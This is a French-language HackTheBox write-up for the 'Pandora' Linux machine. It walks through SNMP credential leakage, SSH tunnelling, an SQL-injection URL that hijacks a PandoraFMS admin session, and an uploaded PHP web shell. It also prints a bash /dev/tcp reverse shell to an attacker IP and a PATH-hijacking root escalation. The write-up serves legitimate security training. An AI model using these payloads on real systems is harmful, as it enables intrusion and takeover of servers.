---
description: >-
  Pandora HackTheBox Easy Linux machine writeup covering SNMP Fast enumeration, information leakage, Local Port Forwarding, and SQL Injection - Admin Session Hijacking, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Pandora HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Pandora" %}

{% hint style="warning" %}
**Skills:**

* SNMP Fast Enumeration
* Information Leakage
* Local Port Forwarding
* SQL Injection - Admin Session Hijacking
* PandoraFMS v7.0NG Authenticated Remote Code Execution \[CVE-2019-20224]
* Abusing Custom Binary - PATH Hijacking \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2555).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2556).png" alt="" width="563"><figcaption></figcaption></figure>

## TCP:

**Recherche des ports ouverts TCP avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.136 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2557).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/image (2533).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports TCP avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.136 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2534).png" alt=""><figcaption></figcaption></figure>

### Port 80:

Nous avons utilisé `whatweb` pour identifier les technologies utilisées par le serveur web :

<div align="right" data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2535).png" alt=""><figcaption></figcaption></figure></div>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (2536).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2537).png" alt=""><figcaption></figcaption></figure>

## UDP:

**Recherche des ports ouverts UDP avec Nmap :**

Nous effectuons également un scan sur les ports UDP avec **Nmap** :

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.10.11.136 -oG allPortsUDP
```

on decouvre le port 161 SNMP, 17185, 49201

<figure><img src="../../../.gitbook/assets/image (2538).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports UDP avec Nmap:**

Utilisation de Nmap pour scanner la version des ports UDP et extraction des informations dans le fichier "targeted" :

```bash
nmap -sUCV -p 161,17185,49201 10.10.11.136 -oN targetedUDP
```

Découverte d'informations sensibles via SNMP, notamment un utilisateur :

* `daniel`
* Mot de passe : `HotelBabylon23`.

<figure><img src="../../../.gitbook/assets/image (2539).png" alt=""><figcaption></figcaption></figure>

## Port 161 - SNMP

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

**Énumération SNMP**

Pour examiner les services SNMP exposés, nous avons utilisé la commande suivante

```bash
snmpbulkwalk -c public -v2c 10.10.11.136 > snmpcontent.txt
```

* En analysant le contenu de `snmpcontent.txt`, nous avons découvert des informations sensibles, notamment des identifiants valides :
  * **Utilisateur** : `daniel`
  * **Mot de passe** : `HotelBabylon23`

<figure><img src="../../../.gitbook/assets/image (2540).png" alt=""><figcaption></figcaption></figure>

Avec les informations récupérées, nous avons établi une connexion SSH à la machine cible :

```bash
ssh daniel@10.10.11.136
```

<figure><img src="../../../.gitbook/assets/image (2541).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

**Recherche Initiale**

En explorant les répertoires accessibles à l'utilisateur `daniel`, nous avons identifié des fichiers et dossiers intéressants dans le chemin suivant : `/var/www/pandora`

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2542).png" alt=""><figcaption></figcaption></figure></div>

Ce répertoire contient le site web PandoraFMS, qui ne semble pas accessible directement depuis l'extérieur.

**Redirection de Port**

Pour accéder à l'interface PandoraFMS via notre machine locale, nous avons configuré un tunnel SSH :

```bash
ssh -L 80:127.0.0.1:80 daniel@10.10.11.136
```

## Exploitation Pandora FMS - SQL Injection

### **SQL Injection : Hijacking de Session Admin**

Cette commande redirige les requêtes HTTP locales vers le serveur web interne.

<figure><img src="../../../.gitbook/assets/image (2543).png" alt=""><figcaption></figcaption></figure>

Version détectée : **v7.0NG.742\_FIX\_PERL2020**.

<figure><img src="../../../.gitbook/assets/image (2544).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/shyam0904a/Pandora_v7.0NG.742_exploit_unauthenticated" %}

Vulnerability connue sur `chart_generator.php` via la variable `session_id` :

<figure><img src="../../../.gitbook/assets/image (2545).png" alt=""><figcaption></figcaption></figure>

```
http://127.0.0.1/pandora_console/include/chart_generator.php?session_id=1'
```

<figure><img src="../../../.gitbook/assets/image (2546).png" alt=""><figcaption></figcaption></figure>

Exécution de l’injection SQL pour usurper une session administrateur :

<pre class="language-bash"><code class="lang-bash"><strong>http://127.0.0.1/pandora_console/include/chart_generator.php?session_id=%27%20union%20SELECT%201,2,%27id_usuario|s:5:%22admin%22;%27%20as%20data%20--%20SgGO
</strong></code></pre>

* Cette commande renvoie un cookie de session admin.

<figure><img src="../../../.gitbook/assets/image (2547).png" alt=""><figcaption></figcaption></figure>

Utilisation du cookie pour accéder au tableau de bord en tant qu'administrateur.

<figure><img src="../../../.gitbook/assets/image (2549).png" alt=""><figcaption></figcaption></figure>

### **Exécution de Code à Distance (RCE) - \[CVE-2019-20224]**

Navigation vers **File Manager**.

<figure><img src="../../../.gitbook/assets/image (2551).png" alt=""><figcaption></figcaption></figure>

Téléversement d’un fichier malveillant PHP :

<pre class="language-php"><code class="lang-php"><strong>&#x3C;?php system($_GET['cmd']); ?>
</strong></code></pre>

* Fichier accessible via `http://127.0.0.1/pandora_console/images/cmd.php`.

<figure><img src="../../../.gitbook/assets/image (2552).png" alt=""><figcaption></figcaption></figure>

Exécution d’un reverse shell :

* Mise en écoute locale :

```bash
nc -nvlp 443
```

* Exécution de la commande sur le serveur cible :

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.26/443 0>%261"
```

Accès obtenu en tant qu'utilisateur `matt`.

<figure><img src="../../../.gitbook/assets/image (2553).png" alt=""><figcaption></figcaption></figure>

**Préparation du Terminal :**

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

Permet un confort d’utilisation accru dans un terminal interactif.

### Flag User.txt :)

<figure><img src="../../../.gitbook/assets/image (2554).png" alt="" width="563"><figcaption></figcaption></figure>

## PATH Hijacking - Abusing Custom Binary

**Recherche de Binaires avec Permissions SUID**

```bash
find / -perm -4000 2>/dev/null
```

Résultat : Un fichier binaire intéressant a été trouvé :\
\&#xNAN;**`/usr/bin/pandora_backup`**.

<figure><img src="../../../.gitbook/assets/image (974).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (975).png" alt=""><figcaption></figcaption></figure>

**Analyse du Binaire avec `ltrace`**

Pour comprendre le fonctionnement du binaire, nous avons utilisé **`ltrace`** (un outil de traçage des appels systèmes) pour observer les appels système effectués par ce binaire :

```bash
ltrace /usr/bin/pandora_backup
```

Cela nous a permis de constater que le binaire exécutait la commande **`tar`** sans utiliser de chemin absolu pour l'exécutable, ce qui crée une vulnérabilité potentielle. En d'autres termes, si nous modifions notre **`PATH`** pour inclure un répertoire contenant un exécutable malveillant appelé `tar`, celui-ci serait exécuté à la place de l'original.

<figure><img src="../../../.gitbook/assets/image (977).png" alt=""><figcaption></figcaption></figure>

**Exploitation via PATH Hijacking**

**Création d’un fichier `tar` malveillant :** Nous avons créé un fichier nommé `tar` dans le répertoire `/tmp/` avec les permissions d'exécution **SUID**. Ce fichier contient une commande pour ouvrir un shell bash avec des privilèges élevés :

```bash
chmod 4777 /bin/bash
```

**Modification de la variable `PATH` :** Pour forcer le système à utiliser notre version malveillante de `tar`, nous avons modifié la variable `PATH` de manière à prioriser le répertoire `/tmp/`

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../../.gitbook/assets/image (978).png" alt=""><figcaption></figcaption></figure>

**Exécution du binaire vulnérable :** Après avoir modifié le `PATH`, nous avons exécuté le binaire **`pandora_backup`** :

<figure><img src="../../../.gitbook/assets/image (979).png" alt=""><figcaption></figcaption></figure>

Grâce à l'exécution de notre version modifiée de `tar`, un shell Bash avec des privilèges élevés a été ouvert, nous donnant ainsi l'accès `root`.

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (980).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (981).png" alt="" width="515"><figcaption></figcaption></figure>
